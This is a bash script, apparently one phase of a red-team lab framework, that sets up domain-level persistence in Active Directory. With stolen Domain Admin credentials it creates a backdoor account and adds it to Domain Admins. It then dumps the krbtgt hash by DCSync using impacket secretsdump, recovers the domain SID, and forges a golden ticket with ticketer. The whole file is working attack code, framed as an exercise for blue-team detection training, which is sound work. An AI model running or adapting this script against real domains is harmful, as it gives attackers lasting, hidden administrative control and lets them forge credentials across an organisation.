#!/bin/bash
#
# Phase 7 - Persistence, domain level (MITRE TA0003 / T1098, T1558.001)
#
# With Domain Admin, establish two independent persistence mechanisms that map
# to the lab's bonus questions ("3rd compromised account" / "golden ticket"):
#   1. Create a rogue domain account and add it to Domain Admins (the planted
#      "3rd account").
#   2. Dump the krbtgt hash + domain SID and forge a golden ticket.
#
# This is the deepest-impact phase; it is intentionally run against the DC with
# the stolen christophe credential so the blue side sees account creation,
# group membership change, and (for the golden ticket) the krbtgt DCSync.
#
# Env (from run.sh): DC_IP, DOMAIN, DOMAIN_NB, OUT. DA cred from $OUT/da_cred.

source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

if [ -z "${DC_IP:-}" ]; then
    err "DC_IP not set (run via run.sh)"
    exit 1
fi
if [ -f "$OUT/da_cred" ]; then
    DA_USER="$(cut -d: -f1 "$OUT/da_cred")"
    DA_PASS="$(cut -d: -f2- "$OUT/da_cred")"
fi
DA_USER="${DA_USER:-christophe}"
DA_PASS="${DA_PASS:-}"
if [ -z "$DA_PASS" ]; then
    err "no Domain Admin credential available (run credential_access first)"
    exit 1
fi

DOMAIN="${DOMAIN:-eisti.pyr}"
DOMAIN_NB="${DOMAIN_NB:-EISTI}"

# The planted backdoor account (the "3rd compromised account" the blue team
# must spot being created and promoted).
ROGUE_USER="${ROGUE_USER:-svc_backup}"
ROGUE_PASS="${ROGUE_PASS:-Backup#W1nter2026!}"

step "creating rogue domain account ${ROGUE_USER} and promoting to Domain Admins"
# Use New-ADUser/Add-ADGroupMember over WinRM: `net user /add /domain` via wmiexec fails
# silently here (no output retrieval, account never lands), PowerShell is reliable and verbose.
# Idempotent: create the account only if missing, then always ensure DA membership.
run nxc winrm "$DC_IP" -u "$DA_USER" -p "$DA_PASS" -d "$DOMAIN" \
    -X "if (-not (Get-ADUser -Filter \"SamAccountName -eq '${ROGUE_USER}'\")) { New-ADUser -Name '${ROGUE_USER}' -SamAccountName '${ROGUE_USER}' -AccountPassword (ConvertTo-SecureString '${ROGUE_PASS}' -AsPlainText -Force) -Enabled \$true }; Add-ADGroupMember -Identity 'Domain Admins' -Members '${ROGUE_USER}' -ErrorAction SilentlyContinue; (Get-ADGroupMember 'Domain Admins').SamAccountName" \
    | tee "$OUT/pers_rogue_account.txt"

step "verifying the rogue account landed in Domain Admins"
run nxc ldap "$DC_IP" -u "$DA_USER" -p "$DA_PASS" -d "$DOMAIN" \
    --groups "Domain Admins" | tee "$OUT/pers_da_members.txt"

step "DCSync: extracting krbtgt hash + domain SID (golden ticket material)"
# secretsdump from the ThePorgs impacket installed by setup.sh.
SECRETSDUMP="$(command -v secretsdump.py || echo /root/.local/bin/secretsdump.py)"
run "$SECRETSDUMP" -just-dc-user krbtgt -outputfile "$OUT/pers_krbtgt" \
    "${DOMAIN}/${DA_USER}:${DA_PASS}@${DC_IP}"

KRBTGT_NT="$(grep -i 'krbtgt:' "$OUT/pers_krbtgt.ntds" 2>/dev/null | head -n1 | awk -F: '{print $4}')"
LOOKUPSID="$(command -v lookupsid.py || echo /root/.local/bin/lookupsid.py)"
DOMAIN_SID="$("$LOOKUPSID" "${DOMAIN}/${DA_USER}:${DA_PASS}@${DC_IP}" 0 2>/dev/null \
              | grep -oiE 'S-1-5-21-[0-9]+-[0-9]+-[0-9]+' | head -n1)"
# Fallback: derive it from the krbtgt object SID (RID 502) via ldap.
if [ -z "$DOMAIN_SID" ]; then
    DOMAIN_SID="$(nxc ldap "$DC_IP" -u "$DA_USER" -p "$DA_PASS" -d "$DOMAIN" \
                  --query "(sAMAccountName=krbtgt)" "objectSid" 2>/dev/null \
                  | grep -oiE 'S-1-5-21-[0-9]+-[0-9]+-[0-9]+' | head -n1)"
fi

if [ -n "$KRBTGT_NT" ] && [ -n "$DOMAIN_SID" ]; then
    step "forging golden ticket for a fake Administrator (impacket ticketer)"
    TICKETER="$(command -v ticketer.py || echo /root/.local/bin/ticketer.py)"
    ( cd "$OUT" && run "$TICKETER" -nthash "$KRBTGT_NT" \
        -domain-sid "$DOMAIN_SID" -domain "$DOMAIN" \
        "golduser" )
    [ -f "$OUT/golduser.ccache" ] && \
        log "golden ticket written to $OUT/golduser.ccache (KRB5CCNAME to use it)"
else
    warn "krbtgt hash or domain SID not recovered; skipping ticket forge"
    warn "  krbtgt_nt=${KRBTGT_NT:-<none>} domain_sid=${DOMAIN_SID:-<none>}"
fi

log "domain persistence complete; evidence under $OUT/pers_*.txt"
